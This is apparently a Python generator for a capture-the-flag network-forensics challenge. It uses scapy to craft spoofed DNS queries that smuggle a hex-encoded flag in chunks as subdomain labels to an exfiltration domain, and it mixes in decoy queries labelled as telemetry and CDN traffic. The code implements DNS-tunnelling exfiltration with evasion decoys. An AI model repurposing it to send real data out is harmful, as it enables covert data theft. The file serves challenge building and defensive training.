from scapy.all import IP, UDP, DNS, DNSQR
import random

from config import (
    DNS_SERVER,
    EXFIL_DOMAIN,
    FLAG,
)


# ============================================================
# LABELS
# ============================================================

LABELS = [
    "blue",
    "amber",
    "red",
    "green",
    "purple",
    "silver",
    "orange",
    "yellow",
    "cyan",
    "violet",
    "black",
    "white",
    "pink",
    "gold",
    "teal",
    "indigo",
]


# ============================================================
# ENCODE FLAG
# ============================================================

def encode_flag(flag):
    return flag.encode().hex()


# ============================================================
# SPLIT DATA
# ============================================================

def split_into_chunks(data, chunk_size=8):

    return [
        data[i:i + chunk_size]
        for i in range(
            0,
            len(data),
            chunk_size
        )
    ]


# ============================================================
# CREATE DNS EXFIL QUERY
# ============================================================

def create_exfil_query(
    src_ip,
    label,
    chunk,
    sport
):

    domain = (
        f"{label}."
        f"{chunk}."
        f"{EXFIL_DOMAIN}"
    )

    return (
        IP(
            src=src_ip,
            dst=DNS_SERVER
        )
        / UDP(
            sport=sport,
            dport=53
        )
        / DNS(
            rd=1,
            qd=DNSQR(
                qname=domain
            )
        )
    )


# ============================================================
# GENERATE REAL EXFIL
# ============================================================

def generate_dns_exfil(
    victim_ip,
    chunk_size=8
):

    encoded = encode_flag(FLAG)

    chunks = split_into_chunks(
        encoded,
        chunk_size
    )

    if len(chunks) > len(LABELS):
        raise ValueError(
            "Not enough DNS labels for flag chunks."
        )

    labeled_chunks = []

    for index, chunk in enumerate(chunks):

        label = LABELS[index]

        labeled_chunks.append(
            {
                "index": index + 1,
                "label": label,
                "chunk": chunk,
            }
        )

    # Shuffle so capture order is not the
    # original flag order.
    random.shuffle(
        labeled_chunks
    )

    packets = []

    for item in labeled_chunks:

        sport = random.randint(
            1024,
            65535
        )

        packet = create_exfil_query(
            victim_ip,
            item["label"],
            item["chunk"],
            sport
        )

        packets.append(packet)

    return packets


# ============================================================
# DNS DECOYS
# ============================================================

def generate_dns_decoys(
    victim_ip,
    count=8
):

    decoy_labels = [
        "cdn",
        "update",
        "status",
        "telemetry",
        "cache",
        "heartbeat",
        "health",
        "resolver",
    ]

    packets = []

    for _ in range(count):

        label = random.choice(
            decoy_labels
        )

        fake_data = "".join(
            random.choice(
                "abcdef0123456789"
            )
            for _ in range(8)
        )

        domain = (
            f"{label}."
            f"{fake_data}."
            f"{EXFIL_DOMAIN}"
        )

        sport = random.randint(
            1024,
            65535
        )

        packet = (
            IP(
                src=victim_ip,
                dst=DNS_SERVER
            )
            / UDP(
                sport=sport,
                dport=53
            )
            / DNS(
                rd=1,
                qd=DNSQR(
                    qname=domain
                )
            )
        )

        packets.append(packet)

    return packets
